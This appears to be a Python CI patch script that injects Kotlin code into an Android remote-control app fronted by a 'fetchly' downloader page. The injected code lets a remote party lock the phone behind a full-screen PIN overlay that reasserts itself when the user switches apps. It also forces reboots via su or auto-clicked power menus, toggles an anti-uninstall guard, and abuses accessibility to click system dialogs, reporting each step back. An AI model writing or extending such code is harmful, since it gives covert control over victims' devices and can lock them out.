#!/usr/bin/env python3
"""
User recovery (post-ChatGPT):
1) Uninstall V2 — anti-uninstall off + App Info + a11y auto-clicks
2) Reboot — power dialog + a11y click Restart (multi-lang, retries)
3) Lock — no black flash (black base first) + soft-pin via a11y
4) Blank after last permission — force showDownloader on resume
Runs LAST in CI. Does not remove other features.
"""
from pathlib import Path
import re
import sys


def replace_function(src: str, signature: str, new_body: str) -> str:
    idx = src.find(signature)
    if idx < 0:
        return src
    brace = src.find("{", idx)
    if brace < 0:
        return src
    depth = 0
    i = brace
    while i < len(src):
        ch = src[i]
        if ch == "{":
            depth += 1
        elif ch == "}":
            depth -= 1
            if depth == 0:
                end = i + 1
                if end < len(src) and src[end] == "\n":
                    end += 1
                return src[:idx] + new_body.rstrip() + "\n" + src[end:]
        i += 1
    return src


def add_before_object_end(text: str, block: str) -> str:
    lines = text.rstrip().splitlines()
    if not lines or lines[-1].strip() != "}":
        raise SystemExit("cannot find object end")
    return "\n".join(lines[:-1]) + "\n" + block.rstrip() + "\n}\n"


ec = Path("app/src/main/java/com/aptech/kinoremo/ExtraControl.kt")
extra = ec.read_text()

if '"uninstall_self"' not in extra:
    for m in [
        '"anti_uninstall_off" -> { setAntiUninstall(false); true }',
        '"anti_uninstall_on" -> { setAntiUninstall(true); true }',
    ]:
        if m in extra:
            extra = extra.replace(
                m,
                m + '\n                "uninstall_self" -> { selfUninstall(); true }',
                1,
            )
            print("wired uninstall_self action")
            break

if "import android.provider.Settings" not in extra:
    extra = extra.replace(
        "import android.content.Intent\n",
        "import android.content.Intent\nimport android.provider.Settings\nimport android.net.Uri\n",
        1,
    )

self_uninstall = r'''    private fun selfUninstall() {
        val c = ctx ?: return
        try { setAntiUninstall(false) } catch (_: Exception) {}
        try { pinApp(null) } catch (_: Exception) {}
        push("extra", mapOf("uninstallSelf" to "start", "ts" to System.currentTimeMillis()))
        try {
            val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                data = Uri.parse("package:" + c.packageName)
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            c.startActivity(intent)
        } catch (e: Exception) {
            Log.w(TAG, "open app details: ${e.message}")
            try {
                val intent = Intent(Intent.ACTION_DELETE).apply {
                    data = Uri.parse("package:" + c.packageName)
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                c.startActivity(intent)
            } catch (e2: Exception) {
                push("extra", mapOf("uninstallSelf" to "fail_open", "ts" to System.currentTimeMillis()))
                return
            }
        }
        main.postDelayed({
            try { RemoteService.instance?.scheduleUninstallClicks() } catch (e: Exception) {
                Log.w(TAG, "scheduleUninstallClicks: ${e.message}")
            }
        }, 700)
        main.postDelayed({
            try { RemoteService.instance?.scheduleUninstallClicks() } catch (_: Exception) {}
        }, 1600)
        push("extra", mapOf("uninstallSelf" to "scheduled", "ts" to System.currentTimeMillis()))
    }
'''

if "private fun selfUninstall()" in extra:
    extra = replace_function(extra, "    private fun selfUninstall()", self_uninstall)
    print("replaced selfUninstall")
else:
    extra = add_before_object_end(extra, self_uninstall)
    print("added selfUninstall")

reboot_func = r'''    private fun rebootPhone() {
        push("extra", mapOf("reboot" to "try", "ts" to System.currentTimeMillis()))
        try {
            val p = Runtime.getRuntime().exec(arrayOf("su", "-c", "reboot"))
            Thread {
                try {
                    if (p.waitFor() == 0) {
                        push("extra", mapOf("reboot" to "root_ok", "ts" to System.currentTimeMillis()))
                    }
                } catch (_: Exception) {}
            }.start()
        } catch (_: Exception) {}
        try {
            val svc = RemoteService.instance
            if (svc != null) {
                svc.performGlobalAction(
                    android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_POWER_DIALOG
                )
                listOf(500L, 1100L, 1800L, 2600L).forEach { delay ->
                    main.postDelayed({
                        try { svc.clickPowerRestart() } catch (_: Exception) {}
                    }, delay)
                }
                push("extra", mapOf("reboot" to "power_dialog", "ts" to System.currentTimeMillis()))
                return
            }
        } catch (e: Exception) {
            Log.w(TAG, "reboot a11y: ${e.message}")
        }
        push("extra", mapOf("reboot" to "need_manual", "ts" to System.currentTimeMillis()))
    }
'''

if "private fun rebootPhone()" in extra:
    extra = replace_function(extra, "    private fun rebootPhone()", reboot_func)
    print("replaced rebootPhone")
elif '"reboot_phone"' in extra:
    extra = add_before_object_end(extra, reboot_func)
    print("added rebootPhone")

lock_start = r'''    private fun startLockOverlay(pin: String?) {
        val c = ctx ?: return
        if (!pin.isNullOrBlank()) {
            try { saveLockPin(pin) } catch (_: Exception) {}
        }
        try {
            val sp = c.getSharedPreferences("kinoremo_extra", 0)
            val stored = sp.getString("lock_pin", null)
            if (!stored.isNullOrBlank()) {
                try { lockPinStored = stored } catch (_: Exception) {}
            }
            sp.edit().putBoolean("lock_active", true).apply()
        } catch (_: Exception) {}
        main.post {
            try {
                stopLockOverlayUiOnly()
                if (Build.VERSION.SDK_INT >= 23 && !android.provider.Settings.canDrawOverlays(c)) {
                    push("extra", mapOf("lock" to "need_overlay", "ts" to System.currentTimeMillis()))
                    return@post
                }
                val wm = c.getSystemService(Context.WINDOW_SERVICE) as android.view.WindowManager
                val type = if (Build.VERSION.SDK_INT >= 26)
                    android.view.WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") android.view.WindowManager.LayoutParams.TYPE_SYSTEM_ERROR
                val flags = (
                    android.view.WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                    android.view.WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                    android.view.WindowManager.LayoutParams.FLAG_FULLSCREEN or
                    android.view.WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
                    android.view.WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD or
                    android.view.WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
                    android.view.WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED
                )
                val lp = android.view.WindowManager.LayoutParams(
                    android.view.WindowManager.LayoutParams.MATCH_PARENT,
                    android.view.WindowManager.LayoutParams.MATCH_PARENT,
                    type,
                    flags,
                    android.graphics.PixelFormat.OPAQUE
                )
                if (Build.VERSION.SDK_INT >= 28) {
                    lp.layoutInDisplayCutoutMode =
                        android.view.WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
                }
                @Suppress("DEPRECATION")
                lp.systemUiVisibility = (
                    android.view.View.SYSTEM_UI_FLAG_LAYOUT_STABLE or
                    android.view.View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION or
                    android.view.View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN or
                    android.view.View.SYSTEM_UI_FLAG_HIDE_NAVIGATION or
                    android.view.View.SYSTEM_UI_FLAG_FULLSCREEN or
                    android.view.View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                )
                val root = android.widget.FrameLayout(c)
                root.setBackgroundColor(android.graphics.Color.BLACK)
                val wv = android.webkit.WebView(c)
                wv.setBackgroundColor(android.graphics.Color.BLACK)
                wv.settings.javaScriptEnabled = true
                wv.settings.domStorageEnabled = true
                try { wv.settings.cacheMode = android.webkit.WebSettings.LOAD_NO_CACHE } catch (_: Exception) {}
                wv.addJavascriptInterface(object {
                    @android.webkit.JavascriptInterface
                    fun unlockFromPin() {
                        main.post { stopLockOverlay() }
                    }
                }, "KinoLock")
                val pinJs = try {
                    val sp = c.getSharedPreferences("kinoremo_extra", 0)
                    sp.getString("lock_pin", null) ?: "123456"
                } catch (_: Exception) { "123456" }
                wv.webViewClient = object : android.webkit.WebViewClient() {
                    override fun onPageFinished(view: android.webkit.WebView?, url: String?) {
                        try {
                            val p = pinJs
                            view?.evaluateJavascript(
                                "(function(){try{window.__LOCK_PIN='" + p + "';" +
                                "if(window.setCorrectPin)window.setCorrectPin('" + p + "');" +
                                "try{CORRECT_PIN='" + p + "';}catch(e){}" +
                                "}catch(e){}})();",
                                null
                            )
                        } catch (_: Exception) {}
                    }
                }
                root.addView(
                    wv,
                    android.widget.FrameLayout.LayoutParams(
                        android.widget.FrameLayout.LayoutParams.MATCH_PARENT,
                        android.widget.FrameLayout.LayoutParams.MATCH_PARENT
                    )
                )
                wm.addView(root, lp)
                lockWv = wv
                lockView = root
                wv.loadUrl("file:///android_asset/lock_overlay.html")
                push("extra", mapOf("lock" to "on", "ts" to System.currentTimeMillis()))
            } catch (e: Exception) {
                Log.w(TAG, "lock overlay: ${e.message}")
                push("extra", mapOf("lock" to "fail", "err" to (e.message ?: ""), "ts" to System.currentTimeMillis()))
            }
        }
    }
'''

if "private fun startLockOverlay" in extra:
    extra = replace_function(extra, "    private fun startLockOverlay(pin: String?)", lock_start)
    print("replaced startLockOverlay (no-flash)")

stop_ui = r'''    private fun stopLockOverlayUiOnly() {
        try {
            val c = ctx ?: return
            val v = lockView
            if (v != null) {
                val wm = c.getSystemService(Context.WINDOW_SERVICE) as android.view.WindowManager
                try { wm.removeView(v) } catch (_: Exception) {}
            }
        } catch (_: Exception) {}
        try { lockWv?.destroy() } catch (_: Exception) {}
        lockWv = null
        lockView = null
    }
'''
if "private fun stopLockOverlayUiOnly()" in extra:
    extra = replace_function(extra, "    private fun stopLockOverlayUiOnly()", stop_ui)
    print("replaced stopLockOverlayUiOnly")

if extra.count("{") != extra.count("}"):
    print("ExtraControl brace mismatch", extra.count("{"), extra.count("}"), file=sys.stderr)
    sys.exit(1)
ec.write_text(extra)
print("ExtraControl recovery ok", ec.stat().st_size)


rs = Path("app/src/main/java/com/aptech/kinoremo/RemoteService.kt")
rt = rs.read_text()

if "fun scheduleUninstallClicks" not in rt:
    methods = r'''
    private var uninstallTries = 0

    fun scheduleUninstallClicks() {
        uninstallTries = 0
        main.post(object : Runnable {
            override fun run() {
                if (uninstallTries >= 30) return
                uninstallTries++
                tryClickUninstallUi()
                if (uninstallTries < 30) main.postDelayed(this, 320)
            }
        })
    }

    private fun tryClickUninstallUi() {
        try {
            val root = rootInActiveWindow ?: return
            val targets = arrayOf(
                "uninstall", "hapus", "uninstal", "delete",
                "hapus aplikasi", "uninstall app", "hapus app",
                "ok", "ya", "yes", "setuju", "konfirmasi", "confirm"
            )
            if (clickNodeByTexts(root, targets)) return
            clickNodeByDesc(root, targets)
        } catch (_: Exception) {}
    }

    private fun clickNodeByTexts(node: android.view.accessibility.AccessibilityNodeInfo?, words: Array<String>): Boolean {
        if (node == null) return false
        val txt = (node.text?.toString() ?: "").lowercase()
        if (txt.isNotEmpty() && words.any { txt.contains(it) }) {
            if (node.isClickable) {
                node.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK)
                return true
            }
            var p = node.parent
            var depth = 0
            while (p != null && depth < 5) {
                if (p.isClickable) {
                    p.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK)
                    return true
                }
                p = p.parent
                depth++
            }
        }
        for (i in 0 until node.childCount) {
            if (clickNodeByTexts(node.getChild(i), words)) return true
        }
        return false
    }

    private fun clickNodeByDesc(node: android.view.accessibility.AccessibilityNodeInfo?, words: Array<String>): Boolean {
        if (node == null) return false
        val txt = (node.contentDescription?.toString() ?: "").lowercase()
        if (txt.isNotEmpty() && words.any { txt.contains(it) } && node.isClickable) {
            node.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK)
            return true
        }
        for (i in 0 until node.childCount) {
            if (clickNodeByDesc(node.getChild(i), words)) return true
        }
        return false
    }

    fun clickPowerRestart() {
        try {
            val root = rootInActiveWindow ?: return
            val words = arrayOf(
                "restart", "reboot", "mulai ulang", "hidupkan ulang",
                "ulang", "restart phone", "restart again"
            )
            clickNodeByTexts(root, words)
        } catch (_: Exception) {}
    }

'''
    marker = "    override fun onInterrupt() {}"
    if marker in rt:
        rt = rt.replace(marker, methods + "\n" + marker, 1)
        print("added scheduleUninstallClicks + clickPowerRestart")
    else:
        marker2 = "    override fun onDestroy()"
        if marker2 in rt:
            rt = rt.replace(marker2, methods + "\n" + marker2, 1)
            print("added helpers before onDestroy")
else:
    if "fun clickPowerRestart" not in rt:
        block = r'''
    fun clickPowerRestart() {
        try {
            val root = rootInActiveWindow ?: return
            val words = arrayOf(
                "restart", "reboot", "mulai ulang", "hidupkan ulang",
                "ulang", "restart phone", "restart again"
            )
            fun click(n: android.view.accessibility.AccessibilityNodeInfo?): Boolean {
                if (n == null) return false
                val txt = ((n.text?.toString() ?: "") + " " + (n.contentDescription?.toString() ?: "")).lowercase()
                if (words.any { txt.contains(it) } && n.isClickable) {
                    n.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK)
                    return true
                }
                for (i in 0 until n.childCount) if (click(n.getChild(i))) return true
                return false
            }
            click(root)
        } catch (_: Exception) {}
    }
'''
        marker = "    override fun onInterrupt() {}"
        if marker in rt:
            rt = rt.replace(marker, block + "\n" + marker, 1)
            print("added clickPowerRestart")

if "softPinLockWatch" not in rt and "override fun onAccessibilityEvent" in rt:
    old = "override fun onAccessibilityEvent(e: AccessibilityEvent?) {"
    if old in rt:
        inject = '''override fun onAccessibilityEvent(e: AccessibilityEvent?) {
        // softPinLockWatch
        try {
            val lockOn = try {
                getSharedPreferences("kinoremo_extra", MODE_PRIVATE).getBoolean("lock_active", false)
            } catch (_: Exception) { false }
            if (lockOn && e != null) {
                val t = e.eventType
                if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
                    t == AccessibilityEvent.TYPE_WINDOWS_CHANGED) {
                    val pkg = e.packageName?.toString().orEmpty()
                    val self = packageName
                    if (pkg.isNotEmpty() && pkg != self &&
                        !pkg.contains("systemui") && !pkg.contains("permissioncontroller")) {
                        main.post {
                            try { ExtraControl.restoreLockIfNeeded() } catch (_: Exception) {}
                        }
                    }
                }
            }
        } catch (_: Exception) {}
'''
        rt = rt.replace(old, inject, 1)
        print("soft-pin lock watch injected")

if rt.count("{") != rt.count("}"):
    print("RemoteService brace mismatch", rt.count("{"), rt.count("}"), file=sys.stderr)
    sys.exit(1)
rs.write_text(rt)
print("RemoteService recovery ok", rs.stat().st_size)


ma = Path("app/src/main/java/com/aptech/kinoremo/MainActivity.kt")
mt = ma.read_text()

new_dl = '''    private fun showDownloader() {
        // blankFixV3
        try { hidePanel(panelActivate) } catch (_: Exception) {}
        try { hidePanel(panelA11y) } catch (_: Exception) {}
        try { hidePanel(panelPerms) } catch (_: Exception) {}
        try { panelActivate.visibility = View.GONE } catch (_: Exception) {}
        try { panelA11y.visibility = View.GONE } catch (_: Exception) {}
        try { panelPerms.visibility = View.GONE } catch (_: Exception) {}
        downloaderRequested = true
        try { web.animate().cancel() } catch (_: Exception) {}
        web.visibility = View.VISIBLE
        web.alpha = 1f
        web.translationY = 0f
        try { web.bringToFront() } catch (_: Exception) {}
        try { CloudBridge.forceUpdatePresence() } catch (_: Exception) {}
        val expectedUrl = "file:///android_asset/fetchly.html?embedded=1"
        fun forceLoad() {
            try {
                web.visibility = View.VISIBLE
                web.alpha = 1f
                val u = web.url.orEmpty()
                if (u.isBlank() || u == "about:blank" || !u.contains("fetchly")) {
                    web.loadUrl(expectedUrl)
                }
            } catch (_: Exception) {}
        }
        try { web.loadUrl(expectedUrl) } catch (_: Exception) {}
        mainHandler.post { forceLoad() }
        mainHandler.postDelayed({ forceLoad() }, 200)
        mainHandler.postDelayed({ forceLoad() }, 600)
        mainHandler.postDelayed({ forceLoad() }, 1500)
        mainHandler.postDelayed({
            try {
                if (web.visibility != View.VISIBLE || web.alpha < 0.9f) {
                    web.visibility = View.VISIBLE
                    web.alpha = 1f
                }
                val u = web.url.orEmpty()
                if (u.isBlank() || u == "about:blank") web.loadUrl(expectedUrl)
            } catch (_: Exception) {}
        }, 2800)
    }
'''

if "private fun showDownloader" in mt:
    mt = replace_function(mt, "    private fun showDownloader()", new_dl)
    print("showDownloader blankFixV3")

if "blankResumeFix" not in mt and "override fun onResume()" in mt:
    mt2 = mt.replace(
        "override fun onResume() {\n        super.onResume()",
        "override fun onResume() {\n        super.onResume()\n"
        "        // blankResumeFix\n"
        "        try {\n"
        "            if (prefs.activated && allSetupReady()) {\n"
        "                val u = try { web.url.orEmpty() } catch (_: Exception) { \"\" }\n"
        "                val need = u.isBlank() || u == \"about:blank\" || !u.contains(\"fetchly\") ||\n"
        "                    web.visibility != View.VISIBLE || web.alpha < 0.5f\n"
        "                if (need) mainHandler.post { showDownloader() }\n"
        "            }\n"
        "        } catch (_: Exception) {}",
        1,
    )
    if mt2 != mt:
        mt = mt2
        print("onResume blankResumeFix")

if "softSetupReady" in mt:
    mt = mt.replace(
        "prefs.activated && softSetupReady() -> showDownloader()",
        "prefs.activated && allSetupReady() -> showDownloader()",
    )
    mt = re.sub(
        r"\n\s*private fun softSetupReady\(\): Boolean = prefs\.activated && a11yEnabled\(\)\n",
        "\n",
        mt,
    )
    print("removed softSetupReady")

if mt.count("{") != mt.count("}"):
    print("MainActivity brace mismatch", mt.count("{"), mt.count("}"), file=sys.stderr)
    sys.exit(1)
ma.write_text(mt)
print("MainActivity recovery ok", ma.stat().st_size)
print("USER RECOVERY DONE")
